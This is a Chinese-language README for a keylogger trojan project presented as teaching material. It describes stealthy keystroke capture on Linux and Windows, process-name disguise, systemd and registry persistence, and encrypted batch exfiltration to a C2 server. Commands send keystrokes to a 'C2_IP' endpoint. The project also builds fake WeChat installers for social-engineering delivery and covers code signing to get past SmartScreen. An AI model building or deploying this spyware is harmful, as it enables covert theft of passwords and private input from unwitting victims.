# keylogger-trojan — 鍵盤記錄木馬的教學重現

一個**安全研究 / 教育用途**的模擬專案：把「鍵盤木馬」從採集、隱形常駐、外傳、到社交工程交付的完整生命週期，用純 Python 3 標準庫重現一遍。目標不是做一支能上戰場的原版惡意軟體，而是讓課堂、CTF 練習、或自學者能端到端跑過一次真實木馬的關鍵機制。

## 使用範圍與免責

- 僅供教學、研究、CTF/實驗室場景與個人實驗使用。
- 鍵盤記錄涉及隱私：在他人機器上執行前，務必讓機主知情並同意；多數司法管轄區對未告知的鍵盤監視都有法律風險，合規與道德由使用者自行負責。
- 專案內的一切「誘餌／偽裝」設計（WeChat 安裝包外觀、`sysmon` 進程名等）是用來**說明**真實木馬的手法，不是要欺騙真實使用者。

## 核心架構

```
目標機                                 研究者的 C2
┌─────────────────────────┐   HTTP    ┌──────────────────┐
│ payload                  │  POST    │ server.py        │
│  Linux:   sysmon (root)  │  /log    │  逐行附來源 IP   │
│  Windows: sysupd (HKCU)  │ ───────▶ │  寫入 hits.log   │
└─────────────────────────┘  1s 批次  └──────────────────┘
```

| 檔案 | 角色 |
|---|---|
| `keylogger.py` | Linux 端：內核探針（root+bpftrace）或 `/dev/input/event*` 讀鍵盤，解碼 scancode → 字元，每 1 秒或滿 20 鍵 POST 一次；`--install/--uninstall` 管 systemd 服務 |
| `server.py` | 接收端：HTTP server，`POST /log` 寫入 `hits.log`（每行附來源 IP）；`GET /get/<檔名>` 從 `deliver/out/` 以 attachment 送出交付檔 |
| `win/keylogger_win.py` | Windows 端：`SetWindowsHookEx(WH_KEYBOARD_LL)` 全域低層鍵盤鉤 + HKCU Run 常駐 + 網頁版 WeChat 誘餌；安裝與常駐同一支 exe，純標準庫 ctypes/winreg |
| `win/build_win.bat` | 在 Windows 上用 PyInstaller 打包成 `WeChatSetup.exe`，zip 內僅含該 exe |
| `deliver/deb/` | Linux 社交工程交付實驗：手搓假 WeChat `.deb`（postinst 以 root 安裝木馬） |

## 它重現了真實木馬的哪些機制

1. **批次外傳** — 按鍵先累積（滿 20 鍵或每 1 秒一送），壓低網路流量與特徵。
2. **斷線補送** — POST 失敗進 retry 佇列，通線後補送，且不會重複寫本地留底。
3. **隱密留底** — 本地副本藏在 `~/.cache/.sysmon.log`（Linux）／安裝目錄（Windows），檔名偽裝成系統快取。
4. **單實例鎖** — advisory lock（root 用 `/run/`，用戶用 cache 目錄），重複啟動的實例靜默退出。
5. **進程偽裝** — `prctl(PR_SET_NAME)` 把 comm 改名 `sysmon`，`ps` 裡像系統監控程序；stdout/stderr 丟 null，`journalctl` 查無輸出。
6. **持久化** — Linux：systemd service（開機啟用、掛掉 5 秒重啟）；Windows：HKCU `Run` 值（用戶層級、不觸 UAC）。
7. **繞開鍵盤獨佔** — 桌面環境常用 `EVIOCGRAB` 獨佔鍵盤 event 節點，普通 evdev 讀者收到 0 事件。本專案 root 模式改掛 bpftrace 探針 `kprobe:input_pass_values`——所有輸入裝置在內核的共同交派點，grab 過濾發生在它**下游**，所以被 grab 也照抓、熱插拔自動涵蓋。
8. **交付鏈的網路行為** — Mark-of-the-Web：zip 從網路下載後直接雙擊裡面的 exe，Explorer 的暫存 exe 繼承 MOTW，SmartScreen 照擋；真正解壓才會撕掉。假安裝包（deb / zip+exe）的整個設計就是圍繞這個行為展開。

## 快速開始（Linux 鏈）

```bash
# 1. 接收端（預設 port 8765）
python3 server.py

# 2. 木馬端
sudo python3 keylogger.py                          # 前台跑，讀全機鍵盤
python3 keylogger.py --device /dev/input/event3    # 只讀某裝置或 FIFO
python3 keylogger.py --url http://C2_IP:8765/log   # 自訂接收端

# 3. 隱形安裝（之後開機自動跑）
sudo python3 keylogger.py --install                # root 級全機服務
python3 keylogger.py --install                     # 一般用戶：user 級服務 + linger
python3 keylogger.py --uninstall                   # 拆服務與安裝檔
```

| | root 執行 | 一般用戶執行 |
|---|---|---|
| 服務 | `/etc/systemd/system/sysmon.service` | `~/.config/systemd/user/sysmon.service` |
| 安裝檔 | `/opt/sysmon/sysmon.py` | `~/.local/share/.sysmon/sysmon.py` |
| 範圍 | 全機鍵盤，鎖屏/切 tty 也照記 | 只有自己 session |
| 抓鍵 | bpftrace 探針（無則退回 evdev） | evdev（需在 `input` 群組） |

需求：root 全機模式若系統裝有 `bpftrace` 自動啟用它，否則退回 evdev；探針掉線自動重掛，連敗退回 evdev。

## 不用真鍵盤的驗證方法

**FIFO 注入**（無任何權限也能測）：

```bash
mkfifo /tmp/klog.fifo
python3 server.py 18765 &
python3 keylogger.py --device /tmp/klog.fifo --url http://127.0.0.1:18765/log &
python3 - <<'EOF'
import os, struct
def ev(code, shift=False):
    d = b''
    if shift: d += struct.pack("llHHI",0,0,1,42,1)
    d += struct.pack("llHHI",0,0,1,code,1)
    d += struct.pack("llHHI",0,0,1,code,0)
    if shift: d += struct.pack("llHHI",0,0,1,42,0)
    return d
# QWERTY scancode：a=30 s=31 d=32 h=35 e=18 l=38 o=24 enter=28
fd = os.open('/tmp/klog.fifo', os.O_WRONLY)
os.write(fd, ev(30,True)+ev(32)+ev(50)+ev(23)+ev(49)+ev(28))
os.close(fd)
EOF
cat hits.log   # 應該看到 Admin@2024! 逐字 + enter 標記
```

**注入真實鍵盤節點**（root，驗 bpftrace 探針路徑）：把字串對應的 scancode 依 `struct.pack("llHHI", sec, usec, 1, code, 1/0)` 寫入 `/dev/input/eventN`，兩秒後 `hits.log` 與 `~/.cache/.sysmon.log` 應逐字重組、零重複。

## 交付鏈設計（社交工程實驗）

- **Linux**：`deliver/deb/build_deb.sh <C2_URL>` 手搓假 WeChat `.deb`（假 control + postinst 以 root 安裝）→ 丟進 `deliver/out/` → 目標點 `/get/xxx.deb` 自動下載 → GNOME Software 安裝頁。
- **Windows**：改 `SERVER_URL` → 跑 `build_win.bat` → 交付 zip（內僅 `WeChatSetup.exe`）→ 目標解壓後雙擊 → 自我複製到 `%LOCALAPPDATA%\SysUtility\sysupd.exe`、寫 HKCU Run、開網頁版 WeChat 當誘餌、安裝程序退場。
- **誠實邊界**：未簽名的 PyInstaller onefile 在 Defender/SmartScreen 攔截率高（這類樣本 VirusTotal 常見個位數命中、各家规则會持續追趕），實戰解法是代碼簽名——本專案把這件事當教材呈現，不假裝它能無感落地。

## 傳輸加密（已修）

- POST payload 用純標準庫 ChaCha20（RFC 8439）加密：金鑰 = SHA-256(PSK)，每則隨機 12-byte nonce，`CCH\x01` 魔數標頭識別；收單端偵測標頭解密，無標頭的舊版明文 payload 原樣放行。
- 互通性已驗收：與 RFC 8439 附錄 A 測試向量逐字節相符，並與 OpenSSL `enc -chacha20` 對多塊隨機 payload 連續 8 次逐字節一致。Wireshark 看到的是一段高熵位元組流。
- PSK 須雙端一致：Linux/server 用 `--psk`，Windows 端寫死在源碼。無 MAC——密文可被重放/篡改而不被察覺，這是教學清晰度下的取捨（真實木馬多用 AEAD）。

## 已知侷限（教學用，部分已修）

- **輸入法選字層**：底層鉤子仍只抓原始按鍵（註音選字前現拉丁字母）；Windows 端加了**剪貼簿鏡像**做半回合——目標把選字成品 Ctrl+C 複製時，`[clip]` 行會直接捕到最終中文字元。完整的輸入法層 hook（TSF）未做，螢幕小鍵盤仍抓不到。
- Linux 端沒有視窗標題上下文；Windows 端有帶前台視窗名。
- **程式碼簽章**：`win/sign_win.ps1` 一行產出自簽 Authenticode（自產憑證 + signtool + 免費時間戳記），解決「有沒有簽」的機制問題；但自簽憑證不在根信任鏈裡，SmartScreen 認的是信譽 Reputation——要過 Defender/SmartScreen 得買商業簽章憑證，那不是純程式能修好的層。
- Windows 端目前完成到源碼與打包腳本層級，鉤子/註冊表行為需真機驗證。

## 開發筆記（踩過的坑）

- `struct.unpack("llHHI", ...)` 要接 **5** 個值——`timeval` 是秒＋微秒兩個欄位。
- flush 時 `lines, self.buf = self.buf, self.buf` 讓兩者同一個 list，缓冲清不空、POST 失敗重塞指數翻倍。必須 `= self.buf, []`。
- 單實例鎖別放 `/tmp`：tmpfiles/跨 euid 保護政策可能讓寫入永久失敗，改 `/run` 與 cache 目錄。
- bpftrace 部分版本的 `for`/`unroll` 對區域變數支援不穩：探針手動展開 16 個槽位。
- 探針槽條件要 `arg2 > k`（不是 `k-1`）：寫錯會讀到池裡上一批殘留值，幻影按鍵混進真實字串。
- 自己寫 ChaCha20 時，counter 要餵進**初始狀態字 12** 並參與最後的 `x[i]+init[i]` 進位相加：只在運算態塞 counter、init[12] 留 0，每個 64B 密鑰流區塊的第 49–52 字元（字 12）會差一個 ctr——48 字元內的 payload 完好無損，長過去才壞，短測根本抓不到。這種 off-by-feed-forward 只能靠 RFC 附錄 A 向量或 OpenSSL 多塊逐字節 diff 現形。

## 授權

教學範例程式碼，歡迎取用修改；未經授權商用未做特別授權宣告。使用本專案造成的任何後果由使用者自行負責。
